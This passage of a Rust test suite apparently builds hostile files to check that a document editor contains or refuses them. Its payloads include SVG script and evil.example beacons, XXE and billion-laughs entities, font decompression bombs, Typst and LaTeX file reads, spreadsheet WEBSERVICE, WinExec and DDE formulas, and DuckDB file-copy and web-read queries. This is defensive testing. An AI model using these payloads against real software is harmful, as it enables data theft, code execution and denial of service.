        )),
    ));
    let url = ctx.canary_url();
    let svg = format!(
        r##"<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="100" height="100" onload="alert(1)">
<script>alert(document.cookie)</script>
<image href="{url}" width="10" height="10"/>
<image xlink:href="https://evil.example/beacon.png" width="10" height="10"/>
<use href="{url}#x"/>
<a href="javascript:alert(1)"><rect width="50" height="50" fill="red"/></a>
<foreignObject width="50" height="50"><iframe xmlns="http://www.w3.org/1999/xhtml" src="https://evil.example/"></iframe></foreignObject>
<style>@import url("https://evil.example/x.css");</style>
<rect x="60" y="60" width="20" height="20" fill="blue"/>
</svg>"##
    );
    v.push(case(
        G,
        "svg-scripts-and-links",
        "An SVG picture with script, event handlers, outside links and a link to a private file",
        image_file("svg", svg.as_bytes()),
        Expect::Contained(rendered(None)),
    ));
    let xxe = format!(
        r#"<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY secret SYSTEM "{url}">]><svg xmlns="http://www.w3.org/2000/svg" width="200" height="40"><text x="0" y="20">&secret;</text></svg>"#
    );
    v.push(case(
        G,
        "svg-external-entity",
        "An SVG that pulls a private file in through an XML entity",
        image_file("svg", xxe.as_bytes()),
        Expect::Contained(rendered(None)),
    ));
    let laughs = r#"<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;"><!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;"><!ENTITY e "&d;&d;&d;&d;&d;&d;&d;&d;&d;&d;"><!ENTITY f "&e;&e;&e;&e;&e;&e;&e;&e;&e;&e;"><!ENTITY g "&f;&f;&f;&f;&f;&f;&f;&f;&f;&f;"><!ENTITY h "&g;&g;&g;&g;&g;&g;&g;&g;&g;&g;"><!ENTITY i "&h;&h;&h;&h;&h;&h;&h;&h;&h;&h;">]><svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><text>&i;</text></svg>"#;
    v.push(case(
        G,
        "svg-billion-laughs",
        "An SVG whose entities expand to a billion letters",
        image_file("svg", laughs.as_bytes()),
        Expect::Contained(rendered(None)),
    ));
    v.push(case(
        G,
        "png-dimension-bomb",
        "A PNG claiming to be 50,000 by 50,000 pixels",
        image_file("png", &png_header(50_000, 50_000)),
        Expect::Contained(rendered(None)),
    ));
    let mut font = b"\0\x01\0\0".to_vec();
    font.extend_from_slice(&[0xFF; 4096]);
    let font_name = blake3_name("fonts", "ttf", &font);
    v.push(case(
        G,
        "garbage-font",
        "A font file that is junk after its header",
        with_parts(
            plain_doc(),
            vec![Entry::stored(font_name.as_bytes(), &font)],
        ),
        Expect::Contained(rendered(None)),
    ));
    // The text asks for a font, so the packed one is unpacked and looked at.
    let asks = || -> Vec<u8> {
        let words = json!({"type": "text", "text": "Words", "marks": {"font": "Packed"}});
        doc_value("Packed font", json!([para("p1", json!([words]))]))
            .to_string()
            .into_bytes()
    };
    const LARGE: usize = 32 * 1024 * 1024;
    for (id, title, says, holds) in [
        (
            "packed-font-bomb",
            "A packed font that says it is 4 KB and unpacks to 32 MB",
            4096,
            LARGE,
        ),
        (
            "packed-font-junk",
            "A packed font whose tables are empty of sense",
            4096,
            4096,
        ),
    ] {
        let font = packed_font(says, holds);
        let name = blake3_name("fonts", "woff2", &font);
        v.push(case(
            G,
            id,
            title,
            with_parts(asks(), vec![Entry::stored(name.as_bytes(), &font)]),
            Expect::Contained(rendered(None)),
        ));
    }
}

/// A WOFF2 font of one table, `says` bytes long by its list of tables, that
/// unpacks to `holds` bytes of zeros.
fn packed_font(says: u32, holds: usize) -> Vec<u8> {
    use std::io::Write;
    let mut packer = brotli::CompressorWriter::new(Vec::new(), 64 * 1024, 1, 22);
    let zeros = vec![0u8; holds];
    let packed = match packer.write_all(&zeros) {
        Ok(()) => packer.into_inner(),
        Err(_) => Vec::new(),
    };
    let mut font = b"wOF2\0\x01\0\0".to_vec();
    let length = u32::try_from(packed.len()).unwrap_or(0);
    font.extend_from_slice(&(length + 51).to_be_bytes());
    font.extend_from_slice(&[0, 1, 0, 0]); // one table
    font.extend_from_slice(&(says + 28).to_be_bytes());
    font.extend_from_slice(&length.to_be_bytes());
    font.resize(48, 0);
    // `head`, and its length, 7 bits a byte.
    font.extend_from_slice(&[1, (says >> 7) as u8 | 0x80]);
    font.push((says & 0x7f) as u8);
    font.extend(packed);
    font
}

fn hostile_text(v: &mut Vec<Case>, ctx: &Ctx) {
    const G: &str = "Hostile text";
    let c = &ctx.canary;
    let tries: [(&str, String); 7] = [
        ("typst-read", format!("#read(\"{c}\")")),
        ("typst-import", format!("#import \"{c}\": *")),
        ("typst-image", format!("#image(\"{c}\")")),
        ("typst-break-out", "] #panic(redteam) [".to_owned()),
        ("typst-eval", "#eval(\"1 + 1\") #sys.inputs".to_owned()),
        (
            "typst-set-page",
            "#set page(width: 1pt, height: 1pt) = Taken over".to_owned(),
        ),
        (
            "markup-chars",
            "\\ * _ ` $ # @ < > [ ] { } ~ = - + / //".to_owned(),
        ),
    ];
    for (id, t) in &tries {
        let literal = (*id == "typst-break-out").then_some("#panic(redteam)");
        v.push(case(
            G,
            id,
            &format!("Typst commands typed as paragraph text: {}", t.trim()),
            text_file(t),
            Expect::Opens(rendered(literal)),
        ));
    }
    let read = format!("#read(\"{c}\")");
    let everywhere = doc_value(
        &read,
        json!([
            {"id": "h1", "content": {"type": "heading", "level": 1, "inlines": [text(&read)]}},
            para("p1", json!([
                text("Note"),
                {"type": "footnote", "inlines": [text(&read)]},
                {"type": "data_pill", "reference": read},
            ])),
            {"id": "l1", "content": {"type": "list", "ordered": false, "items": [{"inlines": [text(&read)]}]}},
        ]),
    );
    let mut everywhere = everywhere;
    everywhere["sections"][0]["title"] = json!(read);
    v.push(case(
        G,
        "typst-everywhere",
        "Typst read commands in the title, a heading, a footnote, a list and a data pill",
        doc_file(everywhere),
        Expect::Contained(rendered(None)),
    ));
    let latex: [(&str, &str); 5] = [
        ("latex-input", "\\input{/etc/passwd}"),
        ("latex-recursion", "\\def\\x{\\x\\x}\\x"),
        ("latex-href", "\\href{javascript:alert(1)}{x}"),
        ("latex-typst", "#read(\"x\") \\text{#panic(1)}"),
        (
            "latex-deep",
            "{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{x}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}",
        ),
    ];
    for (id, latex) in latex {
        v.push(case(
            G,
            id,
            &format!("An equation with {latex}"),
            doc_file(doc_value(
                "Red team",
                json!([
                    {"id": "e1", "content": {"type": "equation", "latex": latex}},
                    para("p1", json!([{"type": "math", "latex": latex}])),
                ]),
            )),
            Expect::Contained(rendered(None)),
        ));
    }
    let deep_latex = format!("{}x{}", "\\frac{".repeat(5_000), "}{1}".repeat(5_000));
    v.push(case(
        G,
        "latex-nesting",
        "An equation nested 5,000 fractions deep",
        doc_file(doc_value(
            "Red team",
            json!([{"id": "e1", "content": {"type": "equation", "latex": deep_latex}}]),
        )),
        Expect::Contained(rendered(None)),
    ));
    for (id, link) in [
        ("link-javascript", "javascript:alert(1)".to_owned()),
        ("link-file", ctx.canary_url()),
        ("link-unc", "\\\\server\\share\\x".to_owned()),
        (
            "link-data",
            "data:text/html,<script>alert(1)</script>".to_owned(),
        ),
        ("link-smb", "smb://server/share".to_owned()),
        ("link-quote", "https://ok.example/\"><script>".to_owned()),
    ] {
        v.push(refused(
            G,
            id,
            &format!("A link to {link}"),
            doc_file(doc_value(
                "Red team",
                json!([para(
                    "p1",
                    json!([{"type": "text", "text": "click", "marks": {"link": link}}])
                )]),
            )),
        ));
    }
    v.push(case(
        G,
        "huge-data-pill-range",
        "A data pill asking for every cell of a sheet",
        doc_file(doc_value(
            "Red team",
            json!([para(
                "p1",
                json!([{"type": "data_pill", "reference": "Sheet1!A1:XFD1048576"}])
            )]),
        )),
        Expect::Contained(rendered(None)),
    ));
}

fn calc(v: &mut Vec<Case>, ctx: &Ctx) {
    const G: &str = "Spreadsheet formulas";
    let url = ctx.canary_url();
    let cells = vec![
        (1, 1, CellInput::Formula(format!("HYPERLINK(\"{url}\")"))),
        (
            2,
            1,
            CellInput::Formula("WEBSERVICE(\"https://evil.example/\")".into()),
        ),
        (3, 1, CellInput::Formula(format!("'{}'!A1", ctx.canary))),
        (4, 1, CellInput::Formula("[1]Sheet1!A1".into())),
        (
            5,
            1,
            CellInput::Formula("CALL(\"kernel32\",\"WinExec\",\"JCJ\",\"calc\",0)".into()),
        ),
        (6, 1, CellInput::Formula("A6+1".into())),
        (7, 1, CellInput::Text("=cmd|' /C calc'!A0".into())),
    ];
    let parts = workbook_entries(&cells);
    let entries: Vec<Entry> = parts
        .iter()
        .map(|(n, d)| Entry::deflated(n.as_bytes(), d))
        .collect();
    v.push(case(
        G,
        "hostile-formulas",
        "Formulas that try to fetch web pages, read files, call Windows or loop forever",
        model_file(&Archive::of(entries).to_bytes()),
        Expect::Contained(vec![Probe::Calc, Probe::Preview]),
    ));
    // Built with a small range, then widened to the whole sheet in the
    // saved file, so making the file does not calculate it here.
    let small = "A10:B11";
    let parts = workbook_entries(&[
        (8, 1, CellInput::Formula(format!("SUM(Sheet1!{small})"))),
        (
            9,
            1,
            CellInput::Formula(format!("COUNTBLANK(Sheet1!{small})")),
        ),
    ]);
    let entries: Vec<Entry> = parts
        .iter()
        .map(|(n, d)| {
            let d = if n.starts_with("xl/worksheets/") {
                replace_all(d, small.as_bytes(), b"A10:XFD1048576")
            } else {
                d.clone()
            };
            Entry::deflated(n.as_bytes(), &d)
        })
        .collect();
    v.push(case(
        G,
        "whole-sheet-formula",
        "A formula over every cell of a sheet, which takes gigabytes to calculate",
        model_file(&Archive::of(entries).to_bytes()),
        Expect::Refused,
    ));
    let mut junk = b"PK\x03\x04".to_vec();
    junk.extend_from_slice(&[0xAB; 2048]);
    v.push(case(
        G,
        "broken-workbook",
        "A spreadsheet that is junk after its ZIP header",
        model_file(&junk),
        Expect::Contained(vec![Probe::Calc]),
    ));
}

fn charts(v: &mut Vec<Case>) {
    const G: &str = "Charts";
    let script = "<script>alert(1)</script>";
    let chart = json!({"charts": {"c1": {
        "kind": "bar",
        "title": format!("{script}</text><a href=\"javascript:alert(1)\">x</a>"),
        "categories": [script, "]]><!--", "&amp;&#x3c;script&#x3e;"],
        "series": [{"name": format!("\"/><image href=\"https://evil.example/b.png\"/>{script}"), "values": [1.0, 2.0, 3.0]}],
        "palette": ["#112233"],
    }}});
    v.push(case(
        G,
        "chart-markup",
        "Script and links hidden in chart titles and labels",
        chart_file(
            chart,
            json!([{"id": "k1", "content": {"type": "chart", "chart": "c1"}}]),
        ),
        Expect::Contained(vec![
            Probe::Chart("c1".into()),
            Probe::Preview,
            Probe::ExportPdf { literal: None },
        ]),
    ));
    let points: Vec<f64> = (0..6_000).map(f64::from).collect();
    let cats: Vec<String> = (0..6_000).map(|i| format!("c{i}")).collect();
    v.push(refused(
        G,
        "too-many-points",
        "A chart with 6,000 points (the limit is 5,000)",
        chart_file(
            json!({"charts": {"c1": {"kind": "bar", "categories": cats, "series": [{"name": "s", "values": points}]}}}),
            json!([]),
        ),
    ));
    v.push(refused(
        G,
        "huge-canvas",
        "A chart one million pixels wide",
        chart_file(
            json!({"charts": {"c1": {"kind": "bar", "categories": ["a"], "series": [{"name": "s", "values": [1.0]}], "width_px": 1_000_000}}}),
            json!([]),
        ),
    ));
    v.push(refused(
        G,
        "bad-colour",
        "A chart colour that is CSS, not a colour",
        chart_file(
            json!({"charts": {"c1": {"kind": "bar", "categories": ["a"], "series": [{"name": "s", "values": [1.0]}], "palette": ["url(https://evil.example/)"]}}}),
            json!([]),
        ),
    ));
}

fn linked_data(v: &mut Vec<Case>, ctx: &Ctx) {
    const G: &str = "Linked data files";
    v.push(case(
        G,
        "csv-to-private-file",
        "A data source linked to a private file on this PC",
        linked_file(&ctx.canary),
        Expect::Contained(vec![Probe::DataLocked("p1".into())]),
    ));
    for (id, path) in [
        ("unc-path", "\\\\evil.example\\share\\loans.csv".to_owned()),
        ("url-path", "https://evil.example/loans.csv".to_owned()),
        ("file-url", ctx.canary_url()),
        ("relative-path", "..\\..\\secret.csv".to_owned()),
        (
            "quote-injection",
            format!("{}'); COPY (SELECT 1) TO ('x", ctx.canary),
        ),
        ("device-path", "\\\\.\\PhysicalDrive0".to_owned()),
    ] {
        v.push(refused(
            G,
            id,
            &format!("A data source linked to {path}"),
            linked_file(&path),
        ));
    }
    v.push(refused(
        G,
        "missing-source",
        "A pipeline reading a source that does not exist",
        data_file(json!({
            "version": 1, "sources": [],
            "pipelines": [{"id": "p1", "input": {"source": "nope"}, "name": "x"}],
        })),
    ));
    v.push(refused(
        G,
        "pipeline-loop",
        "Two pipelines that read each other",
        data_file(json!({
            "version": 1, "sources": [],
            "pipelines": [
                {"id": "pa", "input": {"pipeline": "pb"}, "name": "a"},
                {"id": "pb", "input": {"pipeline": "pa"}, "name": "b"},
            ],
        })),
    ));
}

fn sql(v: &mut Vec<Case>, ctx: &Ctx) {
    const G: &str = "SQL views";
    let c = &ctx.canary;
    let out = ctx.drop_file("dropped.csv");
    let tries = [
        ("copy-to", format!("COPY (SELECT 42) TO '{out}'")),
        (
            "attach",
            format!("ATTACH '{}' AS x", ctx.drop_file("x.duckdb")),
        ),
        ("install-httpfs", "INSTALL httpfs; LOAD httpfs".to_owned()),
        ("read-text", format!("SELECT * FROM read_text('{c}')")),
        (
            "read-csv",
            format!("SELECT * FROM read_csv('{c}', header = false)"),
        ),
        ("read-blob", format!("SELECT * FROM read_blob('{c}')")),
        ("glob", "SELECT * FROM glob('/**')".to_owned()),
        (
            "external-access",
            "SET enable_external_access = true".to_owned(),
        ),
        ("pragma", "PRAGMA database_list".to_owned()),
        ("stacked", format!("SELECT 1; COPY (SELECT 2) TO '{out}'")),
        (
            "web-read",
            "SELECT * FROM 'https://evil.example/x.csv'".to_owned(),
        ),
        ("bare-file", format!("SELECT * FROM '{c}'")),
        (
            "export-database",
            format!("EXPORT DATABASE '{}'", ctx.drop_dir),
        ),
        ("getenv", "SELECT getenv('USERPROFILE')".to_owned()),
    ];
    for (id, q) in tries {
        v.push(case(
            G,
            &format!("sql-{id}"),
            &format!("A saved SQL view: {q}"),
            sql_file(&q),
            Expect::Contained(vec![
                Probe::DataLocked("pv1".into()),
                Probe::SqlApproved("pv1".into()),
            ]),
        ));
    }
}

fn encrypted(v: &mut Vec<Case>) {
    const G: &str = "Protected files";
    let good = encrypted_doc(64 * 1024, Some(vec![b'x'; 400 * 1024]));
    let header = dgd_vault::crypto::HEADER_LEN;
    let mut flipped = good.clone();
    if let Some(b) = flipped.get_mut(header + 100) {
        *b ^= 0x01;
    }
    v.push(refused(
        G,
        "flipped-byte",
        "A protected file with one byte changed",
        flipped,
    ));
    let mut cut = good.clone();
    cut.truncate(good.len().saturating_sub(1000));
    v.push(refused(
        G,
        "truncated",
        "A protected file with its end cut off",
        cut,
    ));
    let chunk = dgd_vault::crypto::CHUNK_SIZE + dgd_vault::crypto::CHUNK_OVERHEAD;
    let mut swapped = good.clone();
    if swapped.len() > header + 3 * chunk {
        let (a, b) = (header, header + chunk);
        let first: Vec<u8> = swapped[a..a + chunk].to_vec();
        let second: Vec<u8> = swapped[b..b + chunk].to_vec();
        swapped[a..a + chunk].copy_from_slice(&second);
        swapped[b..b + chunk].copy_from_slice(&first);
    }
    v.push(refused(
        G,
        "chunks-swapped",
        "A protected file with two encrypted pieces swapped",
        swapped,
    ));
    let mut header_edit = good.clone();
    if let Some(m) = header_edit.get_mut(16..20) {
        m.copy_from_slice(&(4 * 1024 * 1024u32).to_le_bytes());
    }
    v.push(refused(
        G,
        "kdf-4gib",
        "A protected file asking for 4 GiB of memory to unlock",
        header_edit,
    ));
    let mut weak = good;
    if let Some(m) = weak.get_mut(16..20) {
        m.copy_from_slice(&8u32.to_le_bytes());
    }
    v.push(refused(
        G,
        "kdf-weak",
        "A protected file asking for a tiny, easy-to-crack unlock",
        weak,
    ));
}
